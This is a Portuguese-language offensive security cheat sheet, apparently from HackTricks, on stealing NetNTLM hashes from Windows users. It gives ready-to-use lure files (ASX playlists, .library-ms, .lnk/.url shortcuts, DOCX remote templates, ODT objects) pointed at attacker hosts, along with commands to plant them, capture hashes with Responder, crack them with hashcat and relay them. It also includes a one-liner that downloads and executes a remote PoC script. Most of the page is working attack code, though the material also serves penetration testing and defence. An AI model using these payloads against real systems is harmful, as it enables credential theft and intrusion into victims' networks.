# <span class="translation-source-anchor" id="places-to-steal-ntlm-creds"></span>Locais para roubar credenciais NTLM

{{#include ../../banners/hacktricks-training.md}}

**Confira todas as ótimas ideias de [https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/) desde baixar um arquivo do Microsoft Word online até fontes de vazamento de NTLM: https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md e [https://github.com/p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)**<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="writable-smb-share--explorer-triggered-unc-lures-ntlm_theftscflnklibrary-msdesktopini"></span>Compartilhamento SMB gravável + iscas UNC acionadas pelo Explorer (ntlm_theft/SCF/LNK/library-ms/desktop.ini)

Se você consegue **gravar em um compartilhamento que os usuários ou tarefas agendadas acessam pelo Explorer**, coloque arquivos cujos metadados apontem para seu caminho UNC (por exemplo, `\\ATTACKER\share`). A exibição da pasta aciona a **autenticação SMB implícita** e vaza um **NetNTLMv2** para seu listener.<sup>[[1]](#references)</sup>

1. **Gere iscas** (abrange SCF/URL/LNK/library-ms/desktop.ini/Office/RTF/etc.)

```bash
git clone https://github.com/Greenwolf/ntlm_theft && cd ntlm_theft
uv add --script ntlm_theft.py xlsxwriter
uv run ntlm_theft.py -g all -s <attacker_ip> -f lure
```

2. **Coloque-as no compartilhamento gravável** (qualquer pasta que a vítima abra):

```bash
smbclient //victim/share -U 'guest%'
cd transfer\
prompt off
mput lure/*
```

3. **Fique à escuta e quebre o hash**:

```bash
sudo responder -I <iface>          # capture NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt  # autodetects mode 5600
```

O Windows pode acessar vários arquivos de uma só vez; qualquer conteúdo que o Explorer visualize (`BROWSE TO FOLDER`) não exige cliques.

### <span class="translation-source-anchor" id="windows-media-player-playlists-asxwax"></span>Playlists do Windows Media Player (.ASX/.WAX)

Se você conseguir fazer um alvo abrir ou visualizar uma playlist do Windows Media Player sob seu controle, poderá vazar Net‑NTLMv2 apontando a entrada para um caminho UNC. O WMP tentará buscar a mídia referenciada por SMB e se autenticará implicitamente.<sup>[[3]](#references)[[4]](#references)</sup>

Exemplo de payload:

```xml
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://ATTACKER_IP\\share\\track.mp3" />
  </entry>
</asx>
```

Fluxo de coleta e quebra de hash:

```bash
# Capture the authentication
sudo Responder -I <iface>

# Crack the captured NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

### <span class="translation-source-anchor" id="zip-embedded-library-ms-ntlm-leak-cve-2025-2407124055"></span>Vazamento de NTLM por .library-ms incorporado em ZIP (CVE-2025-24071/24055)

O Windows Explorer trata de forma insegura arquivos .library-ms quando eles são abertos diretamente de um arquivo ZIP. Se a definição da biblioteca apontar para um caminho UNC remoto (por exemplo, \\attacker\share), basta navegar até ou iniciar o .library-ms dentro do ZIP para que o Explorer enumere o UNC e envie autenticação NTLM ao invasor. Isso gera um NetNTLMv2 que pode ser quebrado offline ou, potencialmente, retransmitido.<sup>[[2]](#references)</sup>

Arquivo .library-ms mínimo apontando para um UNC do invasor

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <version>6</version>
  <name>Company Documents</name>
  <isLibraryPinned>false</isLibraryPinned>
  <iconReference>shell32.dll,-235</iconReference>
  <templateInfo>
    <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
  </templateInfo>
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\10.10.14.2\share</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

Etapas operacionais
- Crie o arquivo .library-ms com o XML acima (defina seu IP/nome de host).
- Compacte-o (no Windows: Enviar para → Pasta compactada (zipada)) e entregue o ZIP ao alvo.
- Execute um listener de captura de NTLM e aguarde a vítima abrir o .library-ms de dentro do ZIP.


### <span class="translation-source-anchor" id="outlook-calendar-reminder-sound-path-cve-2023-23397--zeroclick-netntlmv2-leak"></span>Caminho do som do lembrete de calendário do Outlook (CVE-2023-23397) – vazamento de Net‑NTLMv2 sem cliques

O Microsoft Outlook para Windows processava a propriedade MAPI estendida PidLidReminderFileParameter nos itens de calendário. Se essa propriedade apontasse para um caminho UNC (por exemplo, \\attacker\share\alert.wav), o Outlook entraria em contato com o compartilhamento SMB quando o lembrete fosse acionado, vazando o Net‑NTLMv2 do usuário sem nenhum clique. Isso foi corrigido em 14 de março de 2023, mas ainda é altamente relevante para frotas legadas/não atualizadas e para a resposta a incidentes históricos.<sup>[[5]](#references)</sup>

Exploração rápida com PowerShell (Outlook COM):

```powershell
# Run on a host with Outlook installed and a configured mailbox
IEX (iwr -UseBasicParsing https://raw.githubusercontent.com/api0cradle/CVE-2023-23397-POC-Powershell/main/CVE-2023-23397.ps1)
Send-CalendarNTLMLeak -recipient user@example.com -remotefilepath "\\10.10.14.2\share\alert.wav" -meetingsubject "Update" -meetingbody "Please accept"
# Variants supported by the PoC include \\host@80\file.wav and \\host@SSL@443\file.wav
```

Lado do listener:

```bash
sudo responder -I eth0  # or impacket-smbserver to observe connections
```

Observações
- A vítima só precisa estar com o Outlook para Windows em execução quando o lembrete for acionado.
- O vazamento fornece Net‑NTLMv2, adequado para quebra offline ou relay (não pass-the-hash).


### <span class="translation-source-anchor" id="lnkurl-icon-based-zeroclick-ntlm-leak-cve202550154--bypass-of-cve202524054"></span>Vazamento NTLM sem clique baseado em ícones de .LNK/.URL (CVE‑2025‑50154 – contorno da CVE‑2025‑24054)

O Windows Explorer renderiza automaticamente os ícones de atalhos. Pesquisas recentes mostraram que, mesmo após a correção da Microsoft de abril de 2025 para atalhos com ícones UNC, ainda era possível acionar a autenticação NTLM sem nenhum clique hospedando o destino do atalho em um caminho UNC e mantendo o ícone local (o contorno da correção recebeu o identificador CVE‑2025‑50154). Basta visualizar a pasta para que o Explorer recupere metadados do destino remoto, enviando NTLM ao servidor SMB do invasor.<sup>[[6]](#references)</sup>

Payload mínimo de Atalho da Internet (.url):

```ini
[InternetShortcut]
URL=http://intranet
IconFile=\\10.10.14.2\share\icon.ico
IconIndex=0
```

Payload de atalho de programa (.lnk) via PowerShell:

```powershell
$lnk = "$env:USERPROFILE\Desktop\lab.lnk"
$w = New-Object -ComObject WScript.Shell
$sc = $w.CreateShortcut($lnk)
$sc.TargetPath = "\\10.10.14.2\share\payload.exe"  # remote UNC target
$sc.IconLocation = "C:\\Windows\\System32\\SHELL32.dll" # local icon to bypass UNC-icon checks
$sc.Save()
```

Ideias de entrega
- Coloque o atalho em um ZIP e faça a vítima navegar por ele.
- Coloque o atalho em um compartilhamento com permissão de gravação que a vítima abrirá.
- Combine-o com outros arquivos-isca na mesma pasta para que o Explorer exiba prévias dos itens.

### <span class="translation-source-anchor" id="no-click-lnk-ntlm-leak-via-extradata-icon-path-cve202625185"></span>Vazamento NTLM sem clique por .LNK via caminho de ícone ExtraData (CVE‑2026‑25185)

O Windows carrega os metadados de `.lnk` durante a **visualização/pré-visualização** (renderização do ícone), não apenas durante a execução. A CVE‑2026‑25185 revela um caminho de análise no qual os blocos **ExtraData** fazem o shell resolver um caminho de ícone e acessar o sistema de arquivos **durante o carregamento**, enviando NTLM para fora quando o caminho é remoto.

Principais condições de acionamento (observadas em `CShellLink::_LoadFromStream`):
- Inclua **DARWIN_PROPS** (`0xa0000006`) em ExtraData (condição para a rotina de atualização do ícone).
- Inclua **ICON_ENVIRONMENT_PROPS** (`0xa0000007`) com **TargetUnicode** preenchido.
- O carregador expande as variáveis de ambiente em `TargetUnicode` e chama `PathFileExistsW` no caminho resultante.

Se `TargetUnicode` for resolvido para um caminho UNC (por exemplo, `\\attacker\share\icon.ico`), **basta visualizar uma pasta** que contenha o atalho para acionar a autenticação de saída. O mesmo caminho de carregamento também pode ser acionado pela **indexação** e pela **verificação do antivírus**, tornando-o uma superfície prática de vazamento sem clique.<sup>[[7]](#references)</sup>

As ferramentas de pesquisa (analisador/gerador/interface) estão disponíveis no projeto **LnkMeMaybe** para criar/inspecionar essas estruturas sem usar a interface gráfica do Windows.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie"></span>Coerção de autenticação WebDAV / validação de credenciais via `davclnt.dll,DavSetCookie`

O **cliente WebDAV** nativo pode ser abusado para forçar a sessão de logon atual a se autenticar em um endpoint **HTTP/WebDAV** arbitrário:

```cmd
rundll32.exe davclnt.dll,DavSetCookie <HOST> http://<TARGET>/C$/Windows
```

Por que isso é útil:
- Contra um **servidor WebDAV controlado pelo atacante**, isso pode provocar **NTLM sobre HTTP** sem instalar um cliente personalizado.
- Contra **hosts internos**, é uma forma discreta de **validar onde as credenciais roubadas são aceitas** antes de se mover lateralmente.<sup>[[9]](#references)</sup>
- O comando é uma boa alternativa quando a **saída SMB é filtrada** , mas **HTTP/WebDAV** ainda está acessível.

Notas operacionais:
- O serviço **WebClient** precisa estar em execução no host de origem.
- `rundll32.exe` carrega `davclnt.dll` e faz com que o Windows processe a autenticação WebDAV usando as **credenciais do usuário atual**.<sup>[[10]](#references)</sup>
- Se você apontar para uma infraestrutura sob seu controle, use um listener/relay HTTP compatível com NTLM, como:

```bash
# Capture or relay NTLM over HTTP/WebDAV
ntlmrelayx.py -t smb://<TARGET> --http-port 80
```

Do ponto de vista da detecção, várias execuções de `rundll32.exe davclnt.dll,DavSetCookie` contra muitos sistemas internos são um forte indício de **validação de credenciais / preparação para movimento lateral semelhante a um ataque de pulverização** , e não de comportamento normal do usuário.<sup>[[9]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="remote-notification-uris-for-webdav-ntlm-coercion"></span>URIs de notificação remota para coerção de NTLM via WebDAV

Se um aplicativo acessar endereços de pop-up ou de visualização da Web configurados remotamente, um endereço `file://` pode coagir a autenticação de saída **sem abrir um documento nem usar um payload executável**. No caso da AOMEI, uma notificação de um pixel apontava para um caminho WebDAV `DavWWWRoot` remoto. O Windows tentou realizar autenticação integrada nesse endereço, expondo um desafio-resposta NetNTLMv2. O gatilho foi o acesso à URI, não a visibilidade do pop-up; ainda assim, depende do manipulador de URI do aplicativo, [do comportamento do Windows WebClient](../../network-services-pentesting/pentesting-web/put-method-webdav.md#client-side-webdav-delivery-and-execution), e da política de autenticação de saída.<sup>[[16]](#references)</sup>

```ini
[PopWindow1]
Address="file://<ATTACKER_IP>/DavWWWRoot/campaign/24hour-flash-sale.html"
Width=1
Height=1
Priority=9999
```

Ao contrário da coerção baseada em comando acima, esse ponto de entrada exige controle de uma [configuração de notificação do software](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#notification-configuration-as-a-second-update-trigger). A janela de um pixel e a prioridade alta mostram que uma notificação discreta ainda pode fazer o cliente acessar a URI.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="office-remote-template-injection-docxdotm-to-coerce-ntlm"></span>Injeção de modelo remoto do Office (.docx/.dotm) para coagir NTLM

Documentos do Office podem fazer referência a um modelo externo. Se você definir o modelo anexado como um caminho UNC, a abertura do documento autenticará via SMB.

Alterações mínimas nas relações DOCX (dentro de word/):

1) Edite word/settings.xml e adicione a referência ao modelo anexado:

```xml
<w:attachedTemplate r:id="rId1337" xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>
```

2) Edite word/_rels/settings.xml.rels e aponte rId1337 para seu UNC:

```xml
<Relationship Id="rId1337" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\\\10.10.14.2\\share\\template.dotm" TargetMode="External" xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>
```

3) Reempacote como .docx e entregue. Execute seu listener de captura SMB e aguarde a abertura.

### <span class="translation-source-anchor" id="odt-external-object-for-smb-authentication"></span>Objeto externo ODT para autenticação SMB

Quando um caminho de upload de documentos aceita `.odt`, mas o alvo não abre arquivos `.docx` do Office, use um objeto externo OpenDocument em vez de um modelo do Office. O `auxiliary/fileformat/odt_badodt` do Metasploit gera um ODT cujo `content.xml` contém uma referência `draw:object` acionada ao abrir, como a abaixo. Defina `LHOST` como o listener SMB, carregue o ODT pelo fluxo de trabalho permitido e capture a resposta NetNTLMv2 de saída quando um usuário ou processador de documentos o abrir. Uma verificação da extensão do nome do arquivo não inspeciona essa URL incorporada; as restrições de NTLM de entrada no alvo não necessariamente impedem a autenticação de saída.<sup>[[15]](#references)</sup>

```xml
<draw:object xlink:href="file://<attacker-ip>/test.jpg" xlink:type="simple" xlink:show="embed" xlink:actuate="onLoad"/>
```

Para ideias sobre o que fazer após a captura, como retransmitir ou abusar do NTLM, confira:

{{#ref}}
README.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Referências
- [1] [HTB: Breach – Compartilhamento gravável como isca + captura com Responder → quebra de NetNTLMv2 → Kerberoast svc_mssql](https://0xdf.gitlab.io/2026/02/10/htb-breach.html)
- [2] [HTB Fluffy – vazamento de autenticação por ZIP .library‑ms (CVE‑2025‑24071/24055) → GenericWrite → AD CS ESC16 até DA (0xdf)](https://0xdf.gitlab.io/2025/09/20/htb-fluffy.html)
- [3] [HTB: Media — vazamento de NTLM pelo WMP → junção NTFS para RCE no webroot → FullPowers + GodPotato para SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [4] [Morphisec – 5 vulnerabilidades de NTLM: ameaças de escalonamento de privilégios não corrigidas na Microsoft](https://www.morphisec.com/blog/5-ntlm-vulnerabilities-unpatched-privilege-escalation-threats-in-microsoft/)
- [5] [MSRC – Microsoft mitiga EoP no Outlook (CVE‑2023‑23397) e explica o vazamento de NTLM via PidLidReminderFileParameter](https://www.microsoft.com/en-us/msrc/blog/2023/03/microsoft-mitigates-outlook-elevation-of-privilege-vulnerability/)
- [6] [Cymulate – Zero-click, um NTLM: desvio do patch de segurança da Microsoft (CVE‑2025‑50154)](https://cymulate.com/blog/zero-click-one-ntlm-microsoft-security-patch-bypass-cve-2025-50154/)
- [7] [TrustedSec – LnkMeMaybe: uma análise de CVE‑2026‑25185](https://trustedsec.com/blog/lnkmemaybe-a-review-of-cve-2026-25185)
- [8] [Ferramentas LnkMeMaybe da TrustedSec](https://github.com/trustedsec/LnkMeMaybe)
- [9] [Rapid7 – Quando o suporte de TI liga: análise de uma campanha ModeloRAT, do Teams ao comprometimento do domínio](https://www.rapid7.com/blog/post/tr-it-support-dissecting-modelorat-campaign-microsoft-teams-compromise)
- [10] [Microsoft Learn – cabeçalho davclnt.h](https://learn.microsoft.com/en-us/windows/win32/api/davclnt/)
- [11] [Splunk – Solicitação WebDAV do Windows Rundll32](https://research.splunk.com/endpoint/320099b7-7eb1-4153-a2b4-decb53267de2/)
- [12] [osandamalith.com - Locais de interesse para roubar hashes NetNTLM](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes)
- [13] [soufianetahiri/TeamsNTLMLeak](https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md)
- [14] [p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [15] [HTB: Hercules — captura de NTLM por objeto externo ODT](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [16] [Google Threat Intelligence Group e Mandiant – Investigando a adulteração efêmera da cadeia de suprimentos](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
